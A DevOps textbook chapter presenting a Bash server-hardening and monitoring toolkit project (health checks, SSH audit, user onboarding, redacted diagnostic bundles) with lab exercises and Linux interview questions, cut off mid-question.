<!-- SOURCE: chapters/phase_01_linux/06_project_01_linux_toolkit.md -->

# Phase 01 (Part 6) — Industry Project 01: NexusOps Linux Server Administration & Automation Toolkit

> **Project Directory:** `projects/phase-01-linux-admin-toolkit/`  
> **Target Environment:** Ubuntu 26.04 LTS (*Resolute Raccoon*) / Ubuntu 24.04 LTS (*Noble Numbat*), cross-compatible with Debian 13 & RHEL 10  
> **Verified Test Harness:** GNU Bash 5.3.20 (offline unit/JSON/bundle tests); Linux-specific commands (`systemctl`, `sshd -T`, `journalctl`, `lsof`) verified against upstream docs for Ubuntu lab VM execution

---

## 1. Business Scenario

**NexusFlow** is a growing B2B SaaS engineering startup preparing to launch its first production environment—beginning with a single cloud compute node (`nexus-app-01`, later joined by Nginx reverse proxies in Phase 02, Ansible fleets in Phase 05, Docker Compose stacks in Phase 09, AWS infrastructure in Phase 11, and Amazon EKS in Phase 12). Before deploying Java 25 / Spring Boot microservices or Python AI services onto this node, the Platform Engineering team must turn a raw Linux image into an **auditable, self-monitoring, hardened server baseline**.

## 2. Business Problem

Ad-hoc manual administration creates five recurring outages on early production servers:
1. Unnoticed disk or **inode exhaustion** takes down databases and Java services overnight.
2. **SSH drift** (cloud-init re-enabling `PasswordAuthentication yes`, `PermitRootLogin`, or Ubuntu `ssh.socket` port mismatches) exposes nodes to credential stuffing.
3. Engineers share generic accounts or grant `NOPASSWD: ALL`, eliminating audit attribution.
4. Crashed daemons remain dead for hours until customers report downtime.
5. During incidents, engineers scramble for 30 minutes running random commands—and accidentally paste secrets into Slack tickets.

## 3. Project Objectives

Deliver a reusable, version-controlled, zero-external-dependency Bash toolkit (`nexus-toolkit`) that:
- Reports CPU load/vCPU saturation, `MemAvailable%`, swap, root disk, failed `systemd` units, and NTP/Chrony sync with **Nagios/Icinga exit codes (`0/1/2/3`)** and **JSON output**.
- Audits **both byte and inode usage**, `journald` footprint, and deleted-but-open file descriptors.
- Audits effective **OpenSSH hardening** (`sshd -T` or offline config files) including `ssh.socket` port mismatches.
- Summarizes security and stability anomalies from `journalctl` or plain auth log files.
- Provisions human ops users (Ed25519 key, locked password) and non-login `--system` accounts idempotently.
- Recovers stopped critical `systemd` units safely with bounded retries and cooldown.
- Packages **mode-`0600` redacted diagnostic bundles** for rapid incident escalation.

## 4. Functional Requirements

| ID | Requirement | Implementing Component |
| :--- | :--- | :--- |
| FR-01 | Host health check returning `0/1/2/3` and valid JSON/text | `bin/syshealth.sh` |
| FR-02 | Real-filesystem byte + inode check, `journald` size, optional `lsof +L1` | `bin/disk_guard.sh` |
| FR-03 | OpenSSH effective-config audit using **first-match-wins** semantics + `ssh.socket` check | `bin/ssh_hardening_check.sh` |
| FR-04 | Event counter for SSH auth failures, invalid users, `sudo` denials, OOM kills, failed units | `bin/log_audit.sh` |
| FR-05 | Idempotent user/service-account onboarding rejecting `root` and DSA keys | `bin/user_onboard.sh` |
| FR-06 | Bounded-retry watchdog for critical `systemd` services (`--dry-run` supported) | `bin/svc_watchdog.sh` |
| FR-07 | Redacted, mode-`0600` `.tar.gz` incident diagnostic bundle | `bin/bundle_diag.sh` |
| FR-08 | Safe `KEY=VALUE` configuration loader (no `source` code execution!) | `lib/common.sh` |

## 5. Non-Functional Requirements

- **Security:** `set -Eeuo pipefail`, strict quoting, no arbitrary `eval`/`source` config execution, `umask 0077` on diagnostics, basic secret redaction, least-privilege `sudoers.d`, `systemd` sandboxing (`ProtectSystem=strict`, `NoNewPrivileges=true`).
- **Portability:** Compatible with GNU Bash 5.2+ and 5.3+ (Ubuntu 24.04/26.04, Debian 13, RHEL 10).
- **Observability:** UTC ISO-8601 timestamps; structured JSON lines consumable by Loki/ELK/Prometheus exporters in Phase 14.
- **Reliability:** Zero-overlap scheduling via `systemd` `.timer` (or `flock` cron fallback), bounded retry cooldowns, deterministic exit codes.
- **Maintainability:** Modular `lib/` helpers separated from `bin/` CLI tools, automated offline unit test suite (`tests/test_toolkit.sh`), `Makefile` lint/test/install targets.
- **Performance:** Each health check executes in `< 1 second` and consumes `< 128 MiB` RAM (`MemoryMax=128M`, `CPUQuota=25%`).

## 6. Technology Selection

| Layer | Choice | Rationale |
| :--- | :--- | :--- |
| Language | GNU Bash 5.2+ / 5.3+ | Native on every target VM; zero extra interpreter/pip dependency; ideal OS CLI glue (Phase 04 introduces Python for API/JSON-heavy automation) |
| Scheduling | `systemd` `.service` + `.timer` | Built-in `Persistent=true`, `RandomizedDelaySec=30`, sandboxing, unified `journald` logs (`cron` provided only as non-`systemd` fallback) |
| Logging | `systemd-journald` + `logrotate` | Structured persistent binary log with hard disk caps; ready for Phase 14 shipping |
| Config format | Restricted `KEY=VALUE` | Eliminates arbitrary shell code injection from config files |
| Testing | Custom Bash harness + `bash -n` + `shellcheck` + Python `json.loads` | Fast offline CI-ready validation without needing root or live VM mutations |

## 7. Architecture Diagram

```mermaid
flowchart TB
    subgraph SCHED["Scheduling & Triggers"]
        TMR["systemd Timer (every 5m, Persistent=true, Jitter=30s)"]
        CRN["Fallback: /etc/cron.d + flock (non-systemd only)"]
        OPS["On-Call Engineer (SSH Ed25519 + scoped sudoers)"]
    end

    subgraph TK["/opt/nexus-toolkit (root:nexusops 0750)"]
        LIB["lib/common.sh & lib/checks.sh (safe KV loader, JSON escape, thresholds)"]
        B1["bin/syshealth.sh"]
        B2["bin/disk_guard.sh"]
        B3["bin/ssh_hardening_check.sh"]
        B4["bin/log_audit.sh"]
        B5["bin/user_onboard.sh"]
        B6["bin/svc_watchdog.sh"]
        B7["bin/bundle_diag.sh"]
        B1 & B2 & B3 & B4 & B5 & B6 & B7 --> LIB
    end

    subgraph CFG["/etc/nexus-toolkit (0640)"]
        TC["toolkit.conf"]
        TE["thresholds.env"]
    end

    subgraph OS["Linux Host Kernel & Subsystems"]
        PROC["/proc (meminfo, loadavg, pressure)"]
        FS["Real Filesystems (df -P / df -Pi / lsof)"]
        SSHD["OpenSSH (sshd -T / ssh.socket)"]
        SYSD["systemd & journald"]
        ACCT["/etc/passwd, /etc/group, ~/.ssh"]
    end

    subgraph OUT["Outputs & Escalation"]
        JRN["Persistent journald (nexus-health)"]
        DIAG["/var/lib/nexus-toolkit/diag/*.tar.gz (0600, redacted)"]
        EXIT["Exit Codes: 0=OK | 1=WARN | 2=CRIT | 3=ERROR"]
    end

    TMR --> B1
    CRN -.-> B1
    OPS --> B2 & B3 & B4 & B5 & B6 & B7
    TC & TE --> TK
    B1 --> PROC & SYSD
    B2 --> FS & SYSD
    B3 --> SSHD
    B4 --> SYSD
    B5 --> ACCT
    B6 --> SYSD
    B7 --> PROC & FS & SYSD
    B1 --> JRN & EXIT
    B7 --> DIAG
```

## 8. Architecture Explanation

- **Least-Privilege Split:** `nexus-toolkit-health.service` runs unprivileged as system user `nexusops` inside a strict `systemd` sandbox (`ProtectSystem=strict`, empty `CapabilityBoundingSet=`). Only actions modifying accounts (`user_onboard.sh`) or restarting daemons (`svc_watchdog.sh`) require root via scoped `sudo`.
- **No-`source` Config Parsing:** `load_kv_config()` in `lib/common.sh` parses strictly `^[A-Z][A-Z0-9_]*=(.*)$` using `printf -v`, preventing accidental command execution if someone injects `$(...)` into a config file.
- **Pure Testable Logic:** Core algorithms (`eval_threshold`, `parse_sshd_effective`, `calc_pct`, `is_valid_username`, `json_escape`) live in `lib/common.sh` and `lib/checks.sh` with zero side effects—enabling fast automated tests on both Linux hosts and developer laptops.
- **Consistent Exit Contract:** `0` (OK), `1` (WARN), `2` (CRIT), `3` (Runtime/Usage Error) matches Nagios/Icinga conventions and maps cleanly onto CI checks and alert triggers.

## 9. Infrastructure Requirements

| Environment | vCPU | RAM | Disk | OS |
| :--- | :---: | :---: | :---: | :--- |
| Local Test / Dev | 1+ | 512 MB | 100 MB | Linux or Windows Git Bash 5.2+ / 5.3+ |
| Lab VM (`nexus-lab-01`) | 2 | 2–4 GB | 20–25 GB | Ubuntu 26.04 LTS or 24.04 LTS (Multipass/Vagrant/EC2) |
| Production Compute Node Baseline | 2–4 | 4–16 GB | 40 GB OS + separate `/var/log` & `/var/lib` LVM/XFS | Ubuntu 26.04 LTS / RHEL 10.3 |

## 10. Complete Folder Structure

```text
projects/phase-01-linux-admin-toolkit/
├── README.md
├── Makefile
├── config/
│   ├── toolkit.conf.example
│   └── thresholds.env.example
├── lib/
│   ├── common.sh
│   └── checks.sh
├── bin/
│   ├── syshealth.sh
│   ├── disk_guard.sh
│   ├── ssh_hardening_check.sh
│   ├── log_audit.sh
│   ├── user_onboard.sh
│   ├── svc_watchdog.sh
│   └── bundle_diag.sh
├── systemd/
│   ├── nexus-toolkit-health.service
│   ├── nexus-toolkit-health.timer
│   ├── nexus-app-sample.service
│   └── ssh-socket-port-override.conf.example
├── ssh/
│   └── 99-nexus-hardening.conf
├── cron/
│   └── nexus-toolkit-cron.example
├── logrotate/
│   └── nexus-toolkit.logrotate
├── security/
│   └── sudoers-nexus-ops.example
└── tests/
    ├── test_toolkit.sh
    └── fixtures/
        ├── sample_sshd_hardened.conf
        ├── sample_sshd_weak.conf
        └── sample_auth.log
```

## 11. Installation Instructions (Ubuntu 26.04 / 24.04 Lab VM)

```bash
# 1. Install minimal recommended utilities (no external runtime needed)
sudo apt-get update && sudo apt-get install -y jq lsof sysstat shellcheck make tar

# 2. Validate & run offline tests before installing anywhere
cd projects/phase-01-linux-admin-toolkit
chmod +x bin/*.sh tests/*.sh
make test

# 3. Install to /opt/nexus-toolkit, /etc/nexus-toolkit, and /etc/systemd/system
sudo make install

# 4. Verify systemd unit syntax & security score, then enable timer
sudo systemd-analyze verify /etc/systemd/system/nexus-toolkit-health.service
sudo systemd-analyze security nexus-toolkit-health.service | tail -n 10
sudo systemctl enable --now nexus-toolkit-health.timer
```

## 12. Complete Source Code (Key Listings — Full Files in `projects/phase-01-linux-admin-toolkit/`)

All executable source files are stored verbatim under `projects/phase-01-linux-admin-toolkit/` so the repository and book never drift. Key architectural excerpts are documented below; review the full files in the companion project directory for complete line-by-line code:

- **`lib/common.sh`:** Safe `load_kv_config()`, UTC ISO logging (`text`/`json`), `json_escape()`, `worst_status()`, `is_uint()`, `is_valid_username()`, `require_root()`, `require_cmd()`.
- **`lib/checks.sh`:** Pure helpers `eval_threshold()`, `parse_sshd_effective()` (OpenSSH first-match-wins stopping at `Match` blocks), `detect_os_name()`, and `calc_pct()`.
- **`bin/syshealth.sh`:** Reads `/proc/meminfo` (`MemAvailable` with `MemFree` fallback for synthetic environments), `/proc/loadavg` normalized by `nproc`, space-safe `df -P /` percentage scanning, `systemctl list-units --state=failed`, and `timedatectl show -p NTPSynchronized`.
- **`bin/disk_guard.sh`:** Iterates `df -P` and `df -Pi` skipping pseudo-filesystems (`tmpfs`, `devtmpfs`, `squashfs`, `overlay`, `udev`, `efivarfs`), checks `journalctl --disk-usage` in MiB, and optionally counts `lsof +L1` open-deleted handles.
- **`bin/ssh_hardening_check.sh`:** Evaluates live `sshd -T` or offline `--config <file>` against 8 core controls (`PermitRootLogin`, `PasswordAuthentication`, `PermitEmptyPasswords`, `KbdInteractiveAuthentication`, `X11Forwarding`, `AllowAgentForwarding`, `MaxAuthTries <= 4`, `AllowGroups`/`AllowUsers`), plus Ubuntu `ssh.socket` port mismatch detection!
- **`bin/log_audit.sh`:** Counts `ssh_failed`, `invalid_user`, `sudo_denied`, `oom_events`, and `service_failed` via `journalctl --since` or `--log-file`.
- **`bin/user_onboard.sh`:** Rejects `root`, invalid usernames, and deprecated `ssh-dss` (DSA) keys; supports `--system` (`nologin`), locked human passwords (`passwd -l`), idempotent group/key insertion, `0700`/`0600` modes, and `--dry-run`.
- **`bin/svc_watchdog.sh`:** Trims comma-separated unit names, runs bounded restart retries (`MAX_RESTARTS`, `RESTART_COOLDOWN_SEC`), supports `--dry-run` and JSON reporting.
- **`bin/bundle_diag.sh`:** Runs under `umask 0077`, captures 12 diagnostic snapshots, pipes through `redact_stream()` masking passwords/tokens/Bearer headers/`AKIA...` keys, writes a mode-`0600` `.tar.gz`, and cleans temp files via global-scoped `EXIT` trap.

> **Real Engineering Bug-Catching Lesson Built Into This Codebase:**  
> During local unit testing under GNU Bash 5.3.20 with `set -Eeuo pipefail` and `IFS=$'\n\t'`, four real-world Bash defects were immediately caught and fixed:
> 1. **`local` variables inside `EXIT` traps:** `local tmp_log` goes out of scope when `main()` returns *before* the global `EXIT` trap runs, throwing `unbound variable` under `set -u`. Fixed by declaring `TMP_LOG=""`, `TMP_CFG=""`, and `WORK_DIR=""` at global scope.
> 2. **`printf '-1'`:** `printf` treats `-1` as an unknown flag! Fixed with `printf '%s' '-1'`.
> 3. **`IFS=$'\n\t'` breaking `read -r a b c`:** Removing space from global `IFS` causes multi-field `read` calls to stuff the entire line into the first variable! Fixed with explicit `IFS=' ' read -r ...` at every space-delimited read.
> 4. **Filesystems with spaces in `df -P /`:** Hardcoding `$5` breaks when the filesystem column contains spaces (e.g., `C:/Program Files/Git` or mapped names). Fixed by scanning fields for `^[0-9]+%$`.

## 13. Complete Configuration Files

Companion configuration files shipped in `projects/phase-01-linux-admin-toolkit/`:
- `config/toolkit.conf.example` → `/etc/nexus-toolkit/toolkit.conf` (`0640`, `root:nexusops`)
- `config/thresholds.env.example` → `/etc/nexus-toolkit/thresholds.env` (`0640`)
- `systemd/nexus-toolkit-health.service` & `.timer` → `/etc/systemd/system/`
- `systemd/nexus-app-sample.service` → hardened reference unit for Java 25 / Spring Boot microservices (Phase 02+)
- `systemd/ssh-socket-port-override.conf.example` → drop-in template for Ubuntu 24.04/26.04 `ssh.socket`
- `ssh/99-nexus-hardening.conf` → OpenSSH 9.6p1/10.2p1 drop-in (rename to `01-` if `50-cloud-init.conf` conflicts!)
- `cron/nexus-toolkit-cron.example` → `flock`-guarded fallback for non-`systemd` hosts
- `logrotate/nexus-toolkit.logrotate` → daily rotation, `compress`, `delaycompress`, 14-day retention
- `security/sudoers-nexus-ops.example` → least-privilege `Cmnd_Alias` drop-in (`visudo -cf` verified!)

## 14. Step-by-Step Implementation Order

1. Create project layout (`lib/`, `bin/`, `config/`, `systemd/`, `ssh/`, `cron/`, `logrotate/`, `security/`, `tests/fixtures/`).
2. Implement `lib/common.sh` and `lib/checks.sh` first so every script shares error handling and exit codes.
3. Implement read-only checks (`syshealth.sh`, `disk_guard.sh`, `ssh_hardening_check.sh`, `log_audit.sh`).
4. Implement mutation/recovery tools (`user_onboard.sh`, `svc_watchdog.sh`) with `--dry-run` defaults.
5. Implement `bundle_diag.sh` with `umask 0077`, secret redaction, and `EXIT` trap cleanup.
6. Write offline fixtures + `tests/test_toolkit.sh`, run `make test`, and fix every defect before deploying.
7. Install onto the Ubuntu lab VM via `sudo make install`, harden OpenSSH (**keep recovery Terminal 1 open!**), and validate `systemctl list-timers`.

## 15. Execution Commands

```bash
# Daily host checks (text and JSON)
/opt/nexus-toolkit/bin/syshealth.sh
/opt/nexus-toolkit/bin/syshealth.sh --json --config /etc/nexus-toolkit/toolkit.conf
sudo /opt/nexus-toolkit/bin/disk_guard.sh --check-deleted
sudo /opt/nexus-toolkit/bin/ssh_hardening_check.sh
sudo /opt/nexus-toolkit/bin/log_audit.sh --since "24 hours ago"

# Dry-run account onboarding before mutating the host
/opt/nexus-toolkit/bin/user_onboard.sh --user alice --group nexusops --ssh-key-file ./alice.pub --dry-run

# Watchdog dry-run check & redacted incident bundle
/opt/nexus-toolkit/bin/svc_watchdog.sh --services "ssh.socket,chronyd,systemd-journald" --dry-run
sudo /opt/nexus-toolkit/bin/bundle_diag.sh --out-dir /var/lib/nexus-toolkit/diag

# Inspect timer execution and logs
systemctl list-timers nexus-toolkit-health.timer
journalctl -u nexus-toolkit-health.service -n 20 --no-pager
```

## 16. Testing and Validation

All offline syntax checks (`bash -n`), 25 unit assertions (`tests/test_toolkit.sh`), strict Python `json.loads()` validation, and redacted diagnostic bundle generation were executed locally against **GNU Bash 5.3.20**.

```text
# 1. Syntax checks across all 10 shell scripts (GNU bash 5.3.20):
OK: bin\bundle_diag.sh        OK: bin\svc_watchdog.sh     OK: lib\common.sh
OK: bin\disk_guard.sh         OK: bin\syshealth.sh        OK: tests\test_toolkit.sh
OK: bin\log_audit.sh          OK: bin\user_onboard.sh
OK: bin\ssh_hardening_check.sh OK: lib\checks.sh

# 2. Offline unit test suite (tests/test_toolkit.sh):
=== Running NexusOps Phase 01 Toolkit Test Suite ===
  [PASS] eval_threshold OK
  [PASS] eval_threshold WARN val
  [PASS] eval_threshold WARN rc
  [PASS] eval_threshold CRIT val
  [PASS] eval_threshold CRIT rc
  [PASS] eval_threshold invalid rc
  [PASS] json_escape quotes+backslash
  [PASS] valid username alice
  [PASS] invalid username Upper
  [PASS] invalid username injection
  [PASS] calc_pct 3/4
  [PASS] calc_pct divide by zero
  [PASS] load_kv_config int
  [PASS] load_kv_config quoted string
  [PASS] ssh_hardening hardened fixture PASS
  [PASS] ssh_hardening weak fixture FAIL
  [PASS] log_audit ssh_failed=1
  [PASS] log_audit oom_events=1
  [PASS] log_audit service_failed=1
  [PASS] log_audit critical exit code 2
  [PASS] user_onboard rejects DSA key
  [PASS] user_onboard rejects root
  [PASS] user_onboard dry-run Ed25519 succeeds
  [PASS] syshealth --help
  [PASS] syshealth emits JSON checks
=== Summary: PASS=25 FAIL=0 ===

# 3. Strict Python json.loads() validation (all 5 JSON payloads parsed cleanly):
JSON OK [ssh_hardened] rc=0: {"ts":"2026-12-23T09:26:25Z","source":"tests/fixtures/sample_sshd_hardened.conf","exit_code":0,"finding_count":0,"findings":[]}
JSON OK [ssh_weak]     rc=2: finding_count=7 (permitrootlogin, passwordauthentication, kbdinteractiveauthentication, x11forwarding, allowagentforwarding, maxauthtries, allowgroups)
JSON OK [log_audit]    rc=2: {"counts":{"ssh_failed":1,"invalid_user":1,"sudo_denied":1,"oom_events":1,"service_failed":1}}
JSON OK [syshealth]    rc=2: valid JSON (disk_root=69% OK; systemd_failed/ntp_sync gracefully SKIP on non-systemd host)
JSON OK [disk_guard]   rc=0: valid JSON (bytes/inodes/journal_mib gracefully handled on non-systemd host)

# 4. Diagnostic bundle generation (POSIX temp directory under Git Bash, exit 0):
ARCHIVE=/tmp/tmp.Amnl7chO9b/nexus-diag-DESKTOP-80OK1HL-20261223T092841Z.tar.gz
  01_os_kernel.txt | 02_uptime_cpu.txt | 03_memory_pressure.txt | 04_disk_inodes.txt | 11_syshealth.json | 12_disk_guard.json
```

*(Note: `05_sockets.txt` through `10_time_sync.txt` appear automatically on Linux hosts where `ss`, `systemctl`, `journalctl`, `dmesg`, and `timedatectl` exist. On Linux ext4/XFS, `chmod 0600` sets `-rw-------`; Windows NTFS under Git Bash does not enforce POSIX mode bits.)*

> **Testing Boundary (Honesty Note):** Live `systemd-analyze`, `sshd -T`, `systemctl is-active ssh.socket`, `journalctl`, and `lsof +L1` checks require a real Linux VM kernel/PID 1 `systemd` host and must be run during your lab deployment step (Section 11).

## 17. Failure Simulation Drills

1. **Weak SSH Regression:** Edit `/etc/ssh/sshd_config.d/00-bad.conf` with `PasswordAuthentication yes` (do *not* reload `sshd`!). Run `sudo /opt/nexus-toolkit/bin/ssh_hardening_check.sh` → confirm exit code `2` flags `passwordauthentication` due to first-match-wins. Remove file and re-run → exit `0`.
2. **Watchdog Recovery:** On a disposable lab VM, stop a non-critical test service (e.g., `sudo systemctl stop cron`), run `sudo /opt/nexus-toolkit/bin/svc_watchdog.sh --services cron`, confirm automatic restart and exit code `1` (recovered).
3. **Diagnostic Secret Redaction:** Confirm `bundle_diag.sh` creates a mode-`0600` `.tar.gz` and test `redact_stream` with synthetic `API_KEY=demo123` / `AKIAIOSFODNN7EXAMPLE` strings to ensure output contains `[REDACTED]`.
4. **Inode / Deleted-Open File Drill:** Combine with Advanced Exercises #9 and #10 and verify `disk_guard.sh --check-deleted` flags the issue immediately.

## 18. Troubleshooting the Toolkit Itself

- **`Config file not found` / `Permission denied`:** Verify `/etc/nexus-toolkit/toolkit.conf` is owned `root:nexusops` mode `0640` and the running user is in `nexusops`.
- **Unit exits cleanly but timer never runs:** Check `systemctl is-enabled nexus-toolkit-health.timer` and `systemctl list-timers --all`.
- **`ssh_hardening_check.sh` fails with `sshd -T` error:** `sshd -T` requires root privileges to read host keys; run with `sudo` or pass `--config <file>`.
- **JSON parsing errors in downstream pipelines:** Inspect `stderr` separately from `stdout`—logs go strictly to `stderr`, JSON payloads strictly to `stdout`.

## 19. Security Implementation Summary

- Zero `eval` / zero `source` on config files.
- Strict POSIX username validation + explicit `root` block + DSA key rejection.
- Hardened `systemd` service unit (`CapabilityBoundingSet=`, `ProtectSystem=strict`, `NoNewPrivileges=true`, `PrivateTmp=true`).
- OpenSSH 9.6/10.2 drop-in enforcing key-only, `AllowGroups`, `LogLevel VERBOSE`, and no agent/X11 forwarding.
- Diagnostic bundles written with `umask 0077` → `0600` archive + pattern-based secret redaction *(always do a manual review before sharing bundles externally; regex redaction is defense-in-depth, not infallible!)*.
- Scoped `sudoers.d` forbidding `ALL` and GTFOBins shells.

## 20. Performance Optimization

- Replaced external `bc` dependency with built-in integer math and a single `awk` invocation.
- Timer includes `RandomizedDelaySec=30` so deploying this toolkit onto 500 nodes (Phase 05 Ansible!) never creates a synchronized CPU/log spike at `:00`.
- `MemoryMax=128M` and `CPUQuota=25%` guarantee health probes can *never* starve production Spring Boot or AI workloads.

## 21. Cost Analysis (Indicative AWS Lab/Prod Pricing Context)

- **Software license cost:** **$0** (GNU Bash, `systemd`, OpenSSH, Ubuntu LTS community support).
- **Compute overhead per node:** `< 0.5%` single vCPU burst for `< 1s` every 5 minutes — effectively **$0 incremental compute cost** on existing nodes.
- **Storage overhead:** Persistent `journald` capped at `2G` + rotated toolkit logs (`< 100 MB`) ≈ negligible (`~$0.16–$0.20/month` on gp3 EBS at typical `$0.08/GB-mo`).
- **Operational ROI:** Prevents multi-hour outages from silent disk/inode exhaustion, SSH lockouts, and slow incident triage—saving thousands of dollars per prevented incident. *(Phase 11 covers exact regional cloud pricing calculators and FinOps budgets.)*

## 22. Production Deployment Strategy

1. Validate in CI (`bash -n`, `shellcheck`, `tests/test_toolkit.sh`) — automated in **Phase 07**.
2. Package & distribute via **Ansible role** across dev → staging → prod — implemented in **Phase 05**.
3. Wire JSON outputs into **Prometheus node_exporter textfile collector / Loki** — implemented in **Phase 14**.
4. Bake OS baseline into **Golden AMI** with Packer/Terraform — implemented in **Phase 10–11**.
5. Replace static SSH keys with **Vault SSH CA or AWS SSM** — implemented in **Phase 11 & 15**.

## 23. Final Deliverables

- Executable, tested toolkit under `projects/phase-01-linux-admin-toolkit/` (7 `bin/` tools, 2 `lib/` modules, 4 `systemd/` files, SSH drop-in, cron fallback, logrotate, `sudoers.d` template, `Makefile`, `README.md`, 3 test fixtures, automated test suite).
- Passing offline validation (`bash -n` across all 10 `.sh` files, 25/25 unit assertions, strict JSON validation, bundle archive smoke test).

## 24. Interview Discussion (Talking Points for This Project)

When presenting **NexusOps Toolkit** in a DevOps/Platform/SRE interview, highlight:
1. **Security engineering choices:** Why you wrote a safe `KEY=VALUE` parser instead of `source`, why `umask 0077` + redaction matters in support bundles, and why you caught first-match-wins `sshd_config.d` precedence (`50-cloud-init.conf`).
2. **Real debugging rigor:** How automated tests caught `local` variables dying before `EXIT` traps, `printf '-1'` flag parsing, and `IFS=$'\n\t'` breaking space-delimited `read`.
3. **Production readiness & evolution:** How a Bash single-node baseline cleanly bridges to **Ansible fleets (Phase 05)**, **Python automation (Phase 04)**, **GitHub Actions `shellcheck` gates (Phase 07)**, and **Prometheus/Loki observability (Phase 14)**.

---

<!-- SOURCE: chapters/phase_01_linux/07_exercises_and_interviews.md -->

# Phase 01 (Part 7) — Practical Exercises and Interview Preparation

## 1.23 Hands-On Practical Exercises (Section H)

Complete these drills on a **disposable Ubuntu 26.04 LTS or 24.04 LTS lab VM** (Multipass/Vagrant/EC2 snapshot). Record commands, outputs, and verification checks in your engineering lab notebook.

### Beginner Exercises

1. **OS & Kernel Fingerprint:** Capture `/etc/os-release`, kernel version (`uname -srmo`), PID 1 binary, CPU architecture, vCPU count (`nproc`), RAM (`free -h`), and time-sync daemon (`chrony` vs. `systemd-timesyncd`). Write a short explanation of why `/bin/sh` differs between Ubuntu (`dash`) and RHEL (`bash`).
2. **Inode & Hard/Soft Link Lab:** Inside `/tmp/linklab`, create `data.txt`, a hard link `data-hard.txt`, and a symlink `data-sym.txt`. Inspect inodes with `ls -lia`. Delete `data.txt` and prove which link retains the data and which becomes dangling. Explain why a deleted 10 GB open log still holds disk space.
3. **Least-Privilege Account & `umask`:** Create system group `labsvc` and non-login service account `labapp`. Set `umask 0027`, create a file and directory, verify resulting octal modes (`stat -c '%a %n'`), and explain why `0640` / `0750` appeared instead of `0666` / `0777`.
4. **Process & Signal Handling:** Launch `sleep 300 &`, inspect `/proc/$!/status` and `/proc/$!/cmdline`, suspend it (`SIGSTOP`), resume it (`SIGCONT`), then terminate cleanly (`SIGTERM`). Verify exit status `143` (`128 + 15`) when waiting on it.

### Intermediate Exercises

5. **Safe SSH Port Migration under `ssh.socket`:** On an Ubuntu 24.04/26.04 VM, change SSH to listen on port `2222` using **both** `/etc/ssh/sshd_config.d/01-port.conf` and a `systemd` drop-in override on `ssh.socket`. Keep Terminal 1 open, confirm via `sudo ss -tlnp`, verify login from Terminal 2, and run `bin/ssh_hardening_check.sh`. Revert cleanly afterward.
6. **Hardened `systemd` Service + Timer:** Convert a custom Bash probe script into a sandboxed `oneshot` `.service` (`ProtectSystem=strict`, `NoNewPrivileges=true`, `MemoryMax=64M`, `PrivateTmp=true`) triggered every 2 minutes by a `.timer` with `Persistent=true` and `RandomizedDelaySec=15`. Compare its `systemd-analyze security` score before and after hardening.
7. **LVM Live Expansion:** Attach a second 2 GB virtual disk (or loop device in a lab VM), create PV → VG (`vg_lab`) → LV (`lv_data`, 1 GB), format as `ext4`, mount via **UUID + `nofail`** in `/etc/fstab`, validate with `sudo findmnt --verify`, then grow it live to 1.8 GB with `lvextend -r` without unmounting.
8. **Toolkit CI Simulation:** Extend `projects/phase-01-linux-admin-toolkit/tests/test_toolkit.sh` to add a new unit test checking `parse_sshd_effective` ignores lines inside a `Match User backup` block. Run `bash -n` and `shellcheck` (on Linux) and verify exit code `0`.

### Advanced Exercises

9. **Simulate & Diagnose Inode Exhaustion:** Create a 20 MB loop-backed `ext4` image formatted with a tiny inode count (`mkfs.ext4 -N 1024`), mount at `/mnt/inode-lab`, exhaust all inodes with `touch`, verify `df -h` still shows ample free MB while `df -i` hits `100%` and file creation fails with `No space left on device`. Identify the culprit directory using `find` and safely recover.
10. **Deleted-Open-File Outage Drill:** Launch `tail -f` / Python script holding an open write descriptor to `/tmp/big.log` (~100 MB), `rm` the file, prove `df` vs. `du` mismatch, locate the offending PID/FD with `sudo lsof +L1`, truncate safely via `: > /proc/<pid>/fd/<fd>`, and verify blocks return immediately without killing the process.
11. **OOM Killer vs. Cgroup v2 Limit:** Run a memory-allocating Python process inside `systemd-run --unit=oom-lab -p MemoryMax=64M -p MemorySwapMax=0 python3 -c "x = bytearray(128*1024*1024)"`. Verify exit status `137`, inspect `journalctl -k` and `systemctl status oom-lab`, and explain why the host itself stayed healthy.
12. **Break-Fix Boot Recovery & Postmortem:** On a **snapshot-backed disposable VM**, add a deliberately wrong UUID (without `nofail`) to `/etc/fstab`, reboot into emergency mode, diagnose with `journalctl -xb`, remount `/` read-write if needed, fix `/etc/fstab`, validate via `findmnt --verify`, reboot cleanly, and write a 1-page blameless postmortem listing preventive guardrails.

---

## 1.24 Interview Preparation (Section I)

### Fundamental Questions

**Q1. What is the difference between kernel space and user space, and how does an application cross between them?**  
*Answer:* Hardware privilege rings (`Ring 0` vs. `Ring 3` on `x86_64`, `EL1` vs. `EL0` on `arm64`) isolate the kernel from applications. User-space programs (Java JVM, Python, Nginx) cannot touch hardware or arbitrary memory directly; they invoke **system calls** (`openat`, `read`, `clone`, `mmap`, `epoll_wait`) usually through `glibc`/`musl`, triggering a controlled CPU trap into kernel mode where VFS, scheduler, memory, network, and LSM checks execute before returning results to user space.

**Q2. Explain the difference between a hard link and a symbolic link.**  
*Answer:* A hard link is a second directory entry pointing to the **same inode number** (cannot cross filesystems or link directories; data persists until both link count and open file-descriptor count reach `0`). A symlink is a separate inode storing a **target pathname string** (works across filesystems and directories; becomes dangling if the target moves or is deleted).

**Q3. What does `free -h`'s `available` column mean versus `free`?**  
*Answer:* Linux opportunistically fills unused RAM with reclaimable **Page Cache** (`buff/cache`) to accelerate disk I/O. Low `free` RAM is normal and healthy. `available` estimates how much memory new applications can allocate immediately (reclaiming clean caches/slabs) without heavy swapping or invoking the OOM killer.

**Q4. Explain POSIX permissions `2770` and `1777`.**  
*Answer:* `2770` sets **SGID** (`2`) + `rwx` owner + `rwx` group + none others—on a shared directory, newly created files automatically inherit the directory's group instead of the creator's primary group. `1777` sets the **sticky bit** (`1`) + world `rwx` (used on `/tmp`): anyone may create files, but only the file owner, directory owner, or `root` can delete or rename someone else's file.

### Intermediate Questions

**Q5. Why did EEVDF replace CFS in Linux 6.6, and what is `sched_ext`?**  
*Answer:* While CFS balanced proportional CPU fairness using red-black trees and heuristics, it struggled to guarantee crisp latency for mixed interactive/request-serving workloads. **EEVDF** (*Earliest Eligible Virtual Deadline First*) became the default `SCHED_NORMAL` scheduler in Linux 6.6, adding **eligibility lag** and **virtual deadlines** so latency-sensitive tasks preempt cleanly. **Linux 6.12** added **`sched_ext`**, allowing teams to load custom BPF CPU schedulers at runtime with EEVDF serving as the automatic safe fallback if the BPF scheduler faults or unloads.

**Q6. What is the difference between a zombie process (`Z`) and a process in uninterruptible sleep (`D`)? How do you fix each?**  
